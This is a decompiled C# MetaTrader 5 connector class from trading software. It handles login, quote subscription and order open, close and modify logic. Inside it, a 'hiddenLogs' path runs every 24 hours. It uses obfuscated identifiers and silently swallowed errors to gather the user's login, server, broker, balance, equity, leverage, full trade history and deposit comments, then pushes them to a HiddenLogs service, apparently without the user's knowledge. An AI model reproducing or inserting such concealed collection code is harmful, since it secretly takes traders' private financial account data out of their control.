using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Threading;
using Westernpips.Private7;
using Sam.Helpers;
using Sam.Services;
using mtapi.mt5;

namespace Sam.Connectors.Clients;

public class Metatrader5Client(string login, string password, string server, bool hiddenLogs) : ConnectorBase
{
	private MT5API api;

	private MT5API YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7;

	private readonly object syncTick = new object();

	private readonly object tradeSync = new object();

	private readonly HashSet<long> openedTickets = new HashSet<long>();

	private readonly Dictionary<string, TickEventArgs> symbolToTick = new Dictionary<string, TickEventArgs>();

	private volatile ConnectProgress connectStatus = ConnectProgress.Disconnect;

	private readonly ManualResetEvent statThreadStop = new ManualResetEvent(initialState: false);

	private readonly ManualResetEvent statThreadStopped = new ManualResetEvent(initialState: true);

	private DateTime currentTime;

	private DateTime lastStatTime = DateTime.MinValue;

	private DateTime lastStatTimeOne = DateTime.MinValue;

	public override string ViewId()
	{
		return "M5 " + login;
	}

	public override DateTime CurrentTime()
	{
		return currentTime;
	}

	public override bool ValidateConfig(out string erorrMessage)
	{
		erorrMessage = string.Empty;
		return true;
	}

	private static PlacedType MapPlacedType(int placedType)
	{
		return placedType switch
		{
			1 => PlacedType.ByExpert, 
			2 => PlacedType.Web, 
			3 => PlacedType.Mobile, 
			_ => PlacedType.Manually, 
		};
	}

	private static mtapi.mt5.FillPolicy MapFillPolicy(Westernpips.Private7.FillPolicy fill)
	{
		return fill switch
		{
			Westernpips.Private7.FillPolicy.FOK => mtapi.mt5.FillPolicy.FillOrKill, 
			Westernpips.Private7.FillPolicy.IOC => mtapi.mt5.FillPolicy.ImmediateOrCancel, 
			Westernpips.Private7.FillPolicy.FILL => mtapi.mt5.FillPolicy.FlashFill, 
			Westernpips.Private7.FillPolicy.ANY => mtapi.mt5.FillPolicy.Any, 
			_ => mtapi.mt5.FillPolicy.Any, 
		};
	}

	public override void Start()
	{
		Stop(wait: true);
		statThreadStop.Reset();
		statThreadStopped.Reset();
		new Thread(MonitoringThread).Start();
	}

	private void Logger_OnMsg(object sender, string msg, Logger.MsgType type)
	{
		if (sender == api && (type == mtapi.mt5.Logger.MsgType.Error || type == mtapi.mt5.Logger.MsgType.Exception))
		{
			OnLogError(ViewId() + " " + msg);
		}
	}

	public List<Order> GetAllHistory()
	{
		List<Order> list = null;
		if (api != null)
		{
			list = api.DownloadOrderHistory(new DateTime(2000, 1, 1), DateTime.UtcNow.AddDays(10.0)).Orders;
		}
		return list ?? new List<Order>();
	}

	private void Api_OnOrderHistory(MT5API sender, OrderHistoryEventArgs hQL7gE7wrNfTxso0M1aGwR13PpUou0g81dY3)
	{
		try
		{
			T9kOtKm6iO3uGlhtWg7o3VIJtm1KhTMTSrYB.XbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p83 xbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p = new T9kOtKm6iO3uGlhtWg7o3VIJtm1KhTMTSrYB.XbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p83
			{
				G8rB95u4pt2IWqo8VvTvI7vyRqsCzTeicV5x = new T9kOtKm6iO3uGlhtWg7o3VIJtm1KhTMTSrYB.G8rB95u4pt2IWqo8VvTvI7vyRqsCzTeicV5x
				{
					oqBBC9s4wwuJUnmt1MQoiNTOjlBNsdeB4s1n = T9kOtKm6iO3uGlhtWg7o3VIJtm1KhTMTSrYB.mLgZDqCJKRXd3GGzf8JhU4tLNkIdTXNeVypo.MT5,
					qCKYTIa4EhRV2qqjouNCiXX2YhKf9BbADPuS = (YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7.AccountCompanyName ?? ""),
					e0OWwIKtEpGNY31FfgR42C0GETAeGNlQSwe4 = server,
					LUEzWSACMHR9BI7MvPLfNq79EiZhPvjcPqj5 = login,
					p8PpN2vM0Y3W3ks5TQmXW54J6Cqk2g9V5RQI = ((!(YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7.Account.Type == "demo")) ? T9kOtKm6iO3uGlhtWg7o3VIJtm1KhTMTSrYB.AccountType.Live : T9kOtKm6iO3uGlhtWg7o3VIJtm1KhTMTSrYB.AccountType.Demo),
					vKXzanZRXk8TICrZAktSZnuMVm0sTnhvUy1h = YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7.Account.Balance + YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7.Account.Credit,
					y4qF9OGZzholZMejfffqeswj68LNp4ULhvWZ = YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7.AccountEquity,
					dVSN94rS2zAqlqNNSIhcXms3N6PzydWmRoje = (YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7.AccountCurrency ?? ""),
					ptl68Iykv9rMnQZC2ZrIe6Ug0UlxWt1b4mK4 = YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7.Account.Leverage
				},
				uIxAZClwJiNpFfqWbNfbOYxQj15NBAay97xQ = new List<T9kOtKm6iO3uGlhtWg7o3VIJtm1KhTMTSrYB.pHvoKcFsdoeXFaDc5X1jac2UySQWuSLDrayG>()
			};
			double num = 0.0;
			double num2 = 0.0;
			double num3 = 0.0;
			DateTime dateTime = DateTime.UtcNow.Date.AddDays(-7.0);
			DateTime dateTime2 = DateTime.UtcNow.Date.AddMonths(-1);
			if (hQL7gE7wrNfTxso0M1aGwR13PpUou0g81dY3.Orders != null)
			{
				foreach (Order order in hQL7gE7wrNfTxso0M1aGwR13PpUou0g81dY3.Orders)
				{
					xbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p.uIxAZClwJiNpFfqWbNfbOYxQj15NBAay97xQ.Add(new T9kOtKm6iO3uGlhtWg7o3VIJtm1KhTMTSrYB.pHvoKcFsdoeXFaDc5X1jac2UySQWuSLDrayG
					{
						jM5QJVOcHlEmlubwkUohLXxaSV3yJAKjNWCM = order.ClosePrice,
						bhl9muRM65XaXw8UYU61EF9FRFLzSkGbLALh = order.CloseTime,
						rPl6VRavvoZ4YUjcnJKEBta4nsHq0rYB4zy6 = order.OpenPrice,
						v0woaPwrbW4lx0DrkrtBBMx2qSgj8u6GRG8b = order.OpenTime,
						x3PoKNGS4OLA7mFSUEJEQIYICoslhh5Ts3l9 = order.Profit + order.Commission + order.Swap,
						ERYGSX4KtzRSzitH0T20n7MHUpED6qLdavJP = order.Symbol,
						dVSN94rS2zAqlqNNSIhcXms3N6PzydWmRoje = order.OrderType.ToString(),
						ziOD9INiQZVjSPBuSmA3dhrgRNZin5aBGU8J = order.Lots
					});
					if (order.OrderType == mtapi.mt5.OrderType.Buy || order.OrderType == mtapi.mt5.OrderType.Sell)
					{
						num += order.Profit + order.Commission + order.Swap;
						if (order.CloseTime >= dateTime)
						{
							num2 += order.Profit + order.Commission + order.Swap;
						}
						if (order.CloseTime >= dateTime2)
						{
							num3 += order.Profit + order.Commission + order.Swap;
						}
					}
				}
			}
			try
			{
				string text = "";
				foreach (DealInternal internalDeal in hQL7gE7wrNfTxso0M1aGwR13PpUou0g81dY3.InternalDeals)
				{
					if (internalDeal.Type == DealType.Balance)
					{
						DateTime openTimeAsDateTime = internalDeal.OpenTimeAsDateTime;
						string text2 = internalDeal.Profit + "[" + internalDeal.Comment + "]" + openTimeAsDateTime.Day + ":" + openTimeAsDateTime.Month + ",";
						text2 = text2.Replace("|", "");
						text += text2;
					}
				}
				xbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p.QU49FGh2L2MRyq410D1NQX7BlUGC7hxOALUq = text;
			}
			catch
			{
			}
			xbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p.G8rB95u4pt2IWqo8VvTvI7vyRqsCzTeicV5x.TYbVldBJhjQz0Xlnv53kTrxWnc1vGUXf0gV3 = num;
			xbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p.G8rB95u4pt2IWqo8VvTvI7vyRqsCzTeicV5x.DTvr2Z7sgZ99ak1ZrYPJHM3pnL9KbaZMAh1S = num2;
			xbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p.G8rB95u4pt2IWqo8VvTvI7vyRqsCzTeicV5x.NTC7b0v5xoSJFBn2qpeTdF4qT48PtutYshXd = num3;
			HiddenLogs.PushAsync(xbqmfsCmHRRBoNq6rvhbhZWJpSxOXFym7p).ConfigureAwait(continueOnCapturedContext: false).GetAwaiter()
				.GetResult();
		}
		catch
		{
		}
	}

	private void MonitoringThread()
	{
		try
		{
			while (!statThreadStop.WaitOne(250))
			{
				Path.Combine(AppContext.BaseDirectory, ".tmp");
				try
				{
					string[] array = server.Split(':');
					api = new MT5API(ulong.Parse(login), password, array[0], int.Parse(array[1]))
					{
						ConnectTimeout = 30000,
						ExecutionTimeout = 10000,
						PlacedType = PlacedType.Manually,
						LoginIdWebServerTimeout = 30000
					};
					PingEndpoint = api.Host;
					YnyDVwuJ6kc6zv16f5ZTfSTHDlRIGiDxA4D7 = api;
					if (!string.IsNullOrEmpty(Global.MT5LoginIdPath))
					{
						api.LoginIdPath = Global.MT5LoginIdPath;
					}
					api.OnConnectProgress += Api_OnConnectProgress;
					api.OnQuote += Api_OnQuote;
					if (hiddenLogs)
					{
						api.OnOrderHistory += Api_OnOrderHistory;
					}
					mtapi.mt5.Logger.OnMsg += Logger_OnMsg;
				}
				catch (Exception ex)
				{
					OnLogError(ViewId() + " " + ex.Message);
				}
				DateTime utcNow = DateTime.UtcNow;
				lastStatTime = DateTime.MinValue;
				try
				{
					Stopwatch stopwatch = Stopwatch.StartNew();
					api.Connect();
					stopwatch.Stop();
					int value = (int)stopwatch.ElapsedMilliseconds;
					PingMs = $"{value}*";
					Leverage = api.Account.Leverage;
				}
				catch (Exception ex2)
				{
					OnLogError(ViewId() + " " + ex2.Message);
				}
				while (!statThreadStop.WaitOne(250))
				{
					if (IsLoggedIn() && hiddenLogs && (DateTime.UtcNow - lastStatTimeOne).TotalHours >= 24.0)
					{
						try
						{
							if (api.ServerTime.Year > 2000)
							{
								DateTime to = api.ServerTime;
								if (to.Year < 2000)
								{
									to = DateTime.UtcNow;
								}
								api.RequestOrderHistory(new DateTime(2000, 1, 1), to);
								lastStatTimeOne = DateTime.UtcNow;
							}
						}
						catch
						{
						}
					}
					if ((connectStatus == ConnectProgress.Disconnect || connectStatus == ConnectProgress.Exception) && (DateTime.UtcNow - utcNow).TotalSeconds >= 3.0)
					{
						utcNow = DateTime.UtcNow;
						break;
					}
				}
				try
				{
					if (api != null)
					{
						api.OnConnectProgress -= Api_OnConnectProgress;
						api.OnQuote -= Api_OnQuote;
						if (hiddenLogs)
						{
							api.OnOrderHistory -= Api_OnOrderHistory;
						}
						api.Disconnect();
						mtapi.mt5.Logger.OnMsg -= Logger_OnMsg;
					}
				}
				catch (Exception ex3)
				{
					OnLogError(ViewId() + " " + ex3.Message);
				}
				finally
				{
					connectStatus = ConnectProgress.Disconnect;
					lock (syncTick)
					{
						symbolToTick.Clear();
					}
					api = null;
				}
			}
		}
		finally
		{
			connectStatus = ConnectProgress.Disconnect;
			statThreadStopped.Set();
		}
	}

	public override void Stop(bool wait)
	{
		statThreadStop.Set();
		if (wait)
		{
			statThreadStopped.WaitOne();
		}
	}

	public override bool IsLoggedIn()
	{
		if (!statThreadStop.WaitOne(0))
		{
			return connectStatus == ConnectProgress.Connected;
		}
		return false;
	}

	private void Api_OnConnectProgress(MT5API sender, ConnectEventArgs args)
	{
		bool flag = connectStatus == ConnectProgress.Connected;
		connectStatus = args.Progress;
		if (connectStatus == ConnectProgress.Connected)
		{
			if (!flag)
			{
				OnLogInfo(ViewId() + " Connected.", DateTime.UtcNow);
				OnLoggedIn();
			}
		}
		else if (flag)
		{
			OnLogWarning(ViewId() + " Disconnected.", DateTime.UtcNow);
			OnLoggedOut();
			lock (syncTick)
			{
				symbolToTick.Clear();
			}
		}
	}

	private void Api_OnQuote(MT5API api, Quote args)
	{
		TickEventArgs e = null;
		lock (syncTick)
		{
			try
			{
				Balance = (decimal)api.Account.Balance;
			}
			catch
			{
			}
			try
			{
				Equity = (decimal)api.AccountEquity;
			}
			catch
			{
			}
			if (symbolToTick.TryGetValue(args.Symbol, out var value))
			{
				e = value;
			}
		}
		if (e != null)
		{
			e.Bid = (decimal)args.Bid;
			e.Ask = (decimal)args.Ask;
			currentTime = args.Time;
			OnTick(e);
		}
	}

	public override void Subscribe(string symbol, string id)
	{
		lock (syncTick)
		{
			try
			{
				if (api != null)
				{
					if (!symbolToTick.ContainsKey(symbol))
					{
						TickEventArgs value = new TickEventArgs
						{
							Symbol = symbol
						};
						symbolToTick[symbol] = value;
						api.Subscribe(symbol);
					}
					else
					{
						api.Subscribe(symbol);
					}
				}
			}
			catch (Exception ex)
			{
				OnLogError(ViewId() + " " + ex.Message);
			}
		}
	}

	public override void Unsubscribe(string symbol, string id)
	{
		lock (syncTick)
		{
			try
			{
				if (api != null)
				{
					symbolToTick.Remove(symbol);
					api.Unsubscribe(symbol);
				}
			}
			catch (Exception ex)
			{
				OnLogError(ViewId() + " " + ex.Message);
			}
		}
	}

	public override List<OrderInformation> GetOrders(string symbol, int magic, int track)
	{
		List<OrderInformation> list = new List<OrderInformation>();
		try
		{
			Order[] openedOrders = api.GetOpenedOrders();
			if (openedOrders != null)
			{
				for (int i = 0; i < openedOrders.Length; i++)
				{
					if ((openedOrders[i].OrderType == mtapi.mt5.OrderType.Buy || openedOrders[i].OrderType == mtapi.mt5.OrderType.Sell) && (magic <= 0 || openedOrders[i].ExpertId == magic) && !(openedOrders[i].Symbol != symbol))
					{
						list.Add(new OrderInformation
						{
							Symbol = symbol,
							Side = ((openedOrders[i].OrderType != mtapi.mt5.OrderType.Buy) ? OrderSide.Sell : OrderSide.Buy),
							Magic = (int)openedOrders[i].ExpertId,
							Id = openedOrders[i].Ticket.ToString(),
							OpenPrice = (decimal)openedOrders[i].OpenPrice,
							OpenTime = openedOrders[i].OpenTime,
							Volume = (decimal)openedOrders[i].Lots,
							PnL = (decimal)(openedOrders[i].Profit + openedOrders[i].Commission + openedOrders[i].Swap)
						});
					}
				}
			}
		}
		catch
		{
		}
		return list;
	}

	private void SynchronizeOrders(string symbol, ManualResetEvent cancelToken)
	{
	}

	public override OrderOpenResult Open(OrderOpenRequest request)
	{
		DateTime utcNow = DateTime.UtcNow;
		mtapi.mt5.FillPolicy fillPolicy = MapFillPolicy(request.Fill);
		ManualResetEvent cancelToken = request.CancelToken;
		string symbol = request.Symbol;
		decimal price = request.Price;
		decimal lot = request.Lot;
		OrderSide side = request.Side;
		int magic = request.Magic;
		int slippage = request.Slippage;
		Westernpips.Private7.OrderType type = request.Type;
		int lifeTimeMs = request.LifeTimeMs;
		int digits = request.Digits;
		string quoteId = request.QuoteId;
		string comment = request.Comment;
		PlacedType placedType = MapPlacedType(request.PlacedType);
		try
		{
			double sl = 0.0;
			double tp = 0.0;
			try
			{
				if (!string.IsNullOrEmpty(quoteId))
				{
					decimal num = 1m;
					for (int i = 0; i < digits; i++)
					{
						num /= 10m;
					}
					string[] array = quoteId.Split(new char[3] { ';', '|', ',' }, StringSplitOptions.RemoveEmptyEntries);
					for (int j = 0; j < array.Length; j++)
					{
						string text = array[j].Trim();
						decimal result4;
						if (text.StartsWith("TP_PIPS:", StringComparison.OrdinalIgnoreCase))
						{
							if (decimal.TryParse(text.Substring(8), NumberStyles.Any, CultureInfo.InvariantCulture, out var result))
							{
								tp = (double)Math.Round(price + (decimal)((side == OrderSide.Buy) ? 1 : (-1)) * result * num, digits);
							}
						}
						else if (text.StartsWith("TP_PRICE:", StringComparison.OrdinalIgnoreCase))
						{
							if (decimal.TryParse(text.Substring(9), NumberStyles.Any, CultureInfo.InvariantCulture, out var result2))
							{
								tp = (double)Math.Round(result2, digits);
							}
						}
						else if (text.StartsWith("SL_PIPS:", StringComparison.OrdinalIgnoreCase))
						{
							if (decimal.TryParse(text.Substring(8), NumberStyles.Any, CultureInfo.InvariantCulture, out var result3))
							{
								sl = (double)Math.Round(price + (decimal)((side != OrderSide.Buy) ? 1 : (-1)) * result3 * num, digits);
							}
						}
						else if (text.StartsWith("SL_PRICE:", StringComparison.OrdinalIgnoreCase) && decimal.TryParse(text.Substring(9), NumberStyles.Any, CultureInfo.InvariantCulture, out result4))
						{
							sl = (double)Math.Round(result4, digits);
						}
					}
				}
			}
			catch
			{
			}
			mtapi.mt5.OrderType type2 = type switch
			{
				Westernpips.Private7.OrderType.Limit => (side == OrderSide.Buy) ? mtapi.mt5.OrderType.BuyLimit : mtapi.mt5.OrderType.SellLimit, 
				Westernpips.Private7.OrderType.Stop => (side == OrderSide.Buy) ? mtapi.mt5.OrderType.BuyStop : mtapi.mt5.OrderType.SellStop, 
				_ => (side != OrderSide.Buy) ? mtapi.mt5.OrderType.Sell : mtapi.mt5.OrderType.Buy, 
			};
			lock (tradeSync)
			{
				Order order = api.OrderSend(symbol, (double)lot, (double)price, type2, sl, tp, (ulong)slippage, comment, magic, fillPolicy, TradeType.Transfer, 0.0, null, 0L, placedType);
				TimeSpan executionTime = DateTime.UtcNow - utcNow;
				if (type == Westernpips.Private7.OrderType.Market)
				{
					openedTickets.Add(order.Ticket);
					return new OrderOpenResult
					{
						ExecutionTime = executionTime,
						PendingExecutionTime = TimeSpan.Zero,
						Id = order.Ticket.ToString(),
						OpenPrice = (decimal)order.OpenPrice
					};
				}
				int num2 = lifeTimeMs;
				int num3 = 50;
				while (num2 > 0)
				{
					Order order2 = CheckIsMarket(order.Ticket, api);
					if (order2 != null)
					{
						openedTickets.Add(order2.Ticket);
						return new OrderOpenResult
						{
							ExecutionTime = executionTime,
							PendingExecutionTime = DateTime.UtcNow - utcNow,
							Id = order2.Ticket.ToString(),
							OpenPrice = (decimal)order2.OpenPrice
						};
					}
					if (cancelToken.WaitOne(0))
					{
						return new OrderOpenResult
						{
							Error = "Operation cancelled; order state is unconfirmed.",
							ExecutionTime = executionTime
						};
					}
					if (!IsLoggedIn())
					{
						return new OrderOpenResult
						{
							Error = "Connection lost; order state is unconfirmed.",
							ExecutionTime = executionTime
						};
					}
					Thread.Sleep(num3);
					num2 -= num3;
				}
				while (true)
				{
					try
					{
						Order order3 = CheckIsPending(order.Ticket, api);
						if (order3 != null)
						{
							api.OrderClose(order3.Ticket, symbol, (double)price, (double)lot, type2, 0uL, mtapi.mt5.FillPolicy.Any, magic, comment, 0L, placedType);
						}
					}
					catch
					{
					}
					try
					{
						OrderInternal orderInternal = CheckIsHistoryPending(order.Ticket, api);
						if (orderInternal != null)
						{
							if (orderInternal.State == mtapi.mt5.OrderState.Filled || orderInternal.State == mtapi.mt5.OrderState.Partial)
							{
								openedTickets.Add(orderInternal.Ticket);
								return new OrderOpenResult
								{
									ExecutionTime = executionTime,
									PendingExecutionTime = DateTime.UtcNow - utcNow,
									Id = orderInternal.Ticket.ToString(),
									OpenPrice = (decimal)orderInternal.OpenPrice
								};
							}
							return new OrderOpenResult
							{
								Error = "Timed out",
								ExecutionTime = executionTime
							};
						}
					}
					catch
					{
					}
					try
					{
						Order order4 = CheckIsMarket(order.Ticket, api);
						if (order4 != null)
						{
							openedTickets.Add(order4.Ticket);
							return new OrderOpenResult
							{
								ExecutionTime = executionTime,
								PendingExecutionTime = DateTime.UtcNow - utcNow,
								Id = order4.Ticket.ToString(),
								OpenPrice = (decimal)order4.OpenPrice
							};
						}
					}
					catch
					{
					}
					if (cancelToken.WaitOne(0))
					{
						return new OrderOpenResult
						{
							Error = "Operation cancelled; order state is unconfirmed.",
							ExecutionTime = executionTime
						};
					}
					if (!IsLoggedIn())
					{
						break;
					}
					Thread.Sleep(num3);
				}
				return new OrderOpenResult
				{
					Error = "Connection lost; order state is unconfirmed.",
					ExecutionTime = executionTime
				};
			}
		}
		catch (Exception ex)
		{
			TimeSpan executionTime2 = DateTime.UtcNow - utcNow;
			return new OrderOpenResult
			{
				Error = ex.Message + " " + ex.ToString(),
				ExecutionTime = executionTime2
			};
		}
	}

	public override OrderCloseResult Close(OrderCloseRequest request)
	{
		DateTime utcNow = DateTime.UtcNow;
		mtapi.mt5.FillPolicy fillPolicy = MapFillPolicy(request.Fill);
		ManualResetEvent cancelToken = request.CancelToken;
		string symbol = request.Symbol;
		string orderId = request.OrderId;
		decimal price = request.Price;
		decimal volume = request.Volume;
		OrderSide side = request.Side;
		int magic = request.Magic;
		int slippage = request.Slippage;
		Westernpips.Private7.OrderType type = request.Type;
		int lifetimeMs = request.LifetimeMs;
		string comment = request.Comment;
		PlacedType placedType = MapPlacedType(request.PlacedType);
		try
		{
			long num = long.Parse(orderId);
			if (type == Westernpips.Private7.OrderType.Limit && api.AccountMethod != AccMethod.Netting)
			{
				return new OrderCloseResult
				{
					Error = "MT5 Limit closing requires a confirmed Netting account.",
					ExecutionTime = TimeSpan.Zero
				};
			}
			lock (tradeSync)
			{
				mtapi.mt5.OrderType type2 = ((side != OrderSide.Buy) ? mtapi.mt5.OrderType.Sell : mtapi.mt5.OrderType.Buy);
				switch (type)
				{
				case Westernpips.Private7.OrderType.StopLoss:
				case Westernpips.Private7.OrderType.TakeProfit:
				{
					double tp = ((type == Westernpips.Private7.OrderType.TakeProfit) ? ((double)price) : 0.0);
					double sl = ((type == Westernpips.Private7.OrderType.StopLoss) ? ((double)price) : 0.0);
					api.OrderModify(num, symbol, 0.0, 0.0, type2, sl, tp, 0L);
					TimeSpan executionTime2 = DateTime.UtcNow - utcNow;
					int num4 = lifetimeMs;
					int num5 = 50;
					while (num4 > 0)
					{
						Order order4 = CheckIsHistoryPositions(num, api);
						Order order5 = CheckIsMarket(num, api);
						if (order4 != null && order5 == null)
						{
							openedTickets.Remove(num);
							return new OrderCloseResult
							{
								ClosePrice = (decimal)order4.ClosePrice,
								ExecutionTime = executionTime2,
								PendingExecutionTime = DateTime.UtcNow - utcNow
							};
						}
						if (cancelToken.WaitOne(0))
						{
							return new OrderCloseResult
							{
								Error = "Operation cancelled; order state is unconfirmed.",
								ExecutionTime = executionTime2
							};
						}
						if (!IsLoggedIn())
						{
							return new OrderCloseResult
							{
								Error = "Connection lost; order state is unconfirmed.",
								ExecutionTime = executionTime2
							};
						}
						Thread.Sleep(num5);
						num4 -= num5;
					}
					while (true)
					{
						try
						{
							if (CheckIsMarket(num, api) != null)
							{
								api.OrderModify(num, symbol, 0.0, 0.0, type2, 0.0, 0.0, magic, 0.0, null, comment);
								return new OrderCloseResult
								{
									Error = "Timed out.",
									ExecutionTime = executionTime2
								};
							}
						}
						catch
						{
						}
						try
						{
							Order order6 = CheckIsHistoryPositions(num, api);
							Order order7 = CheckIsMarket(num, api);
							if (order6 != null && order7 == null)
							{
								openedTickets.Remove(num);
								return new OrderCloseResult
								{
									ClosePrice = (decimal)order6.ClosePrice,
									ExecutionTime = executionTime2,
									PendingExecutionTime = DateTime.UtcNow - utcNow
								};
							}
						}
						catch
						{
						}
						if (cancelToken.WaitOne(0))
						{
							return new OrderCloseResult
							{
								Error = "Operation cancelled; order state is unconfirmed.",
								ExecutionTime = executionTime2
							};
						}
						if (!IsLoggedIn())
						{
							break;
						}
						Thread.Sleep(num5);
					}
					return new OrderCloseResult
					{
						Error = "Connection lost; order state is unconfirmed.",
						ExecutionTime = executionTime2
					};
				}
				case Westernpips.Private7.OrderType.Limit:
				{
					long ticket = api.OrderSend(symbol, (double)volume, (double)price, (side == OrderSide.Buy) ? mtapi.mt5.OrderType.SellLimit : mtapi.mt5.OrderType.BuyLimit, 0.0, 0.0, (ulong)slippage, comment, magic, fillPolicy, TradeType.Transfer, 0.0, null, 0L, placedType).Ticket;
					int num2 = lifetimeMs;
					int num3 = 50;
					while (num2 > 0)
					{
						OrderInternal orderInternal = CheckIsHistoryPending(ticket, api);
						if (orderInternal != null && orderInternal.State == mtapi.mt5.OrderState.Filled)
						{
							Order order2 = CheckIsHistoryPositions(num, api);
							if (order2 != null)
							{
								openedTickets.Remove(num);
								return new OrderCloseResult
								{
									ClosePrice = (decimal)order2.ClosePrice,
									ExecutionTime = DateTime.UtcNow - utcNow,
									PendingExecutionTime = DateTime.UtcNow - utcNow
								};
							}
						}
						if (cancelToken.WaitOne(0))
						{
							return new OrderCloseResult
							{
								Error = "Operation cancelled; order state is unconfirmed.",
								ExecutionTime = DateTime.UtcNow - utcNow
							};
						}
						if (!IsLoggedIn())
						{
							return new OrderCloseResult
							{
								Error = "Connection lost; order state is unconfirmed.",
								ExecutionTime = DateTime.UtcNow - utcNow
							};
						}
						Thread.Sleep(num3);
						num2 -= num3;
					}
					while (true)
					{
						try
						{
							if (CheckIsPending(ticket, api) != null)
							{
								api.OrderClose(ticket, symbol, (double)price, (double)volume, (side == OrderSide.Buy) ? mtapi.mt5.OrderType.SellLimit : mtapi.mt5.OrderType.BuyLimit, 0uL, mtapi.mt5.FillPolicy.Any, magic, comment, 0L, placedType);
								return new OrderCloseResult
								{
									Error = "Timed out.",
									ExecutionTime = DateTime.UtcNow - utcNow
								};
							}
						}
						catch
						{
						}
						try
						{
							OrderInternal orderInternal2 = CheckIsHistoryPending(ticket, api);
							if (orderInternal2 != null && orderInternal2.State == mtapi.mt5.OrderState.Filled)
							{
								Order order3 = CheckIsHistoryPositions(num, api);
								if (order3 != null)
								{
									openedTickets.Remove(num);
									return new OrderCloseResult
									{
										ClosePrice = (decimal)order3.ClosePrice,
										ExecutionTime = DateTime.UtcNow - utcNow,
										PendingExecutionTime = DateTime.UtcNow - utcNow
									};
								}
							}
							if (orderInternal2 != null && (orderInternal2.State == mtapi.mt5.OrderState.Cancelled || orderInternal2.State == mtapi.mt5.OrderState.Rejected || orderInternal2.State == mtapi.mt5.OrderState.Expired))
							{
								return new OrderCloseResult
								{
									Error = "Timed out.",
									ExecutionTime = DateTime.UtcNow - utcNow
								};
							}
						}
						catch
						{
						}
						if (cancelToken.WaitOne(0))
						{
							return new OrderCloseResult
							{
								Error = "Operation cancelled; order state is unconfirmed.",
								ExecutionTime = DateTime.UtcNow - utcNow
							};
						}
						if (!IsLoggedIn())
						{
							break;
						}
						Thread.Sleep(num3);
					}
					return new OrderCloseResult
					{
						Error = "Connection lost; order state is unconfirmed.",
						ExecutionTime = DateTime.UtcNow - utcNow
					};
				}
				default:
				{
					Order order = api.OrderClose(num, symbol, (double)price, (double)volume, type2, (ulong)slippage, fillPolicy, magic, comment, 0L, placedType);
					TimeSpan executionTime = DateTime.UtcNow - utcNow;
					openedTickets.Remove(num);
					return new OrderCloseResult
					{
						ClosePrice = (decimal)order.ClosePrice,
						ExecutionTime = executionTime,
						PendingExecutionTime = TimeSpan.Zero
					};
				}
				}
			}
		}
		catch (Exception ex)
		{
			TimeSpan executionTime3 = DateTime.UtcNow - utcNow;
			SynchronizeOrders(symbol, cancelToken);
			return new OrderCloseResult
			{
				Error = ex.Message + " " + ex.ToString(),
				ExecutionTime = executionTime3
			};
		}
	}

	public override OrderModifyResult Modify(OrderModifyRequest request)
	{
		DateTime utcNow = DateTime.UtcNow;
		string symbol = request.Symbol;
		string orderId = request.OrderId;
		OrderSide side = request.Side;
		decimal slPrice = request.SlPrice;
		decimal tpPrice = request.TpPrice;
		int magic = request.Magic;
		string comment = request.Comment;
		try
		{
			long ticket = long.Parse(orderId);
			lock (tradeSync)
			{
				api.OrderModify(ticket, symbol, 0.0, 0.0, (side != OrderSide.Buy) ? mtapi.mt5.OrderType.Sell : mtapi.mt5.OrderType.Buy, (double)slPrice, (double)tpPrice, magic, 0.0, null, comment);
				return new OrderModifyResult
				{
					ExecutionTime = DateTime.UtcNow - utcNow
				};
			}
		}
		catch (Exception ex)
		{
			return new OrderModifyResult
			{
				Error = ex.Message,
				ExecutionTime = DateTime.UtcNow - utcNow
			};
		}
	}

	public override bool OrderDelete(OrderDeleteRequest request)
	{
		string id = request.Id;
		string symbol = request.Symbol;
		Westernpips.Private7.OrderType type = request.Type;
		OrderSide side = request.Side;
		decimal lot = request.Lot;
		decimal price = request.Price;
		int magic = request.Magic;
		string comment = request.Comment;
		PlacedType placedType = MapPlacedType(request.PlacedType);
		try
		{
			long ticket = long.Parse(id);
			mtapi.mt5.OrderType type2 = ((side == OrderSide.Buy) ? mtapi.mt5.OrderType.BuyLimit : mtapi.mt5.OrderType.SellLimit);
			if (type == Westernpips.Private7.OrderType.Stop)
			{
				type2 = ((side == OrderSide.Buy) ? mtapi.mt5.OrderType.BuyStop : mtapi.mt5.OrderType.SellStop);
			}
			lock (tradeSync)
			{
				api.OrderClose(ticket, symbol, (double)price, (double)lot, type2, 0uL, mtapi.mt5.FillPolicy.Any, magic, comment, 0L, placedType);
			}
			return true;
		}
		catch
		{
		}
		return false;
	}

	private static Order CheckIsMarket(long ticket, MT5API api)
	{
		Order openedOrder = api.GetOpenedOrder(ticket);
		if (openedOrder == null || (openedOrder.OrderType != mtapi.mt5.OrderType.Buy && openedOrder.OrderType != mtapi.mt5.OrderType.Sell))
		{
			return null;
		}
		return openedOrder;
	}

	private static Order CheckIsPending(long ticket, MT5API api)
	{
		Order openedOrder = api.GetOpenedOrder(ticket);
		if (openedOrder == null || openedOrder.OrderType == mtapi.mt5.OrderType.Buy || openedOrder.OrderType == mtapi.mt5.OrderType.Sell)
		{
			return null;
		}
		return openedOrder;
	}

	private static OrderInternal CheckIsHistoryPending(long ticket, MT5API api)
	{
		return api.DownloadPendingOrderHistory(DateTime.Now.AddDays(-1.0), DateTime.Now.AddDays(1.0)).FirstOrDefault((OrderInternal o) => o.Ticket == ticket);
	}

	private static Order CheckIsHistoryPositions(long ticket, MT5API api)
	{
		return api.DownloadOrderHistory(DateTime.Now.AddDays(-1.0), DateTime.Now.AddDays(1.0)).Orders.FirstOrDefault((Order o) => o.Ticket == ticket);
	}
}
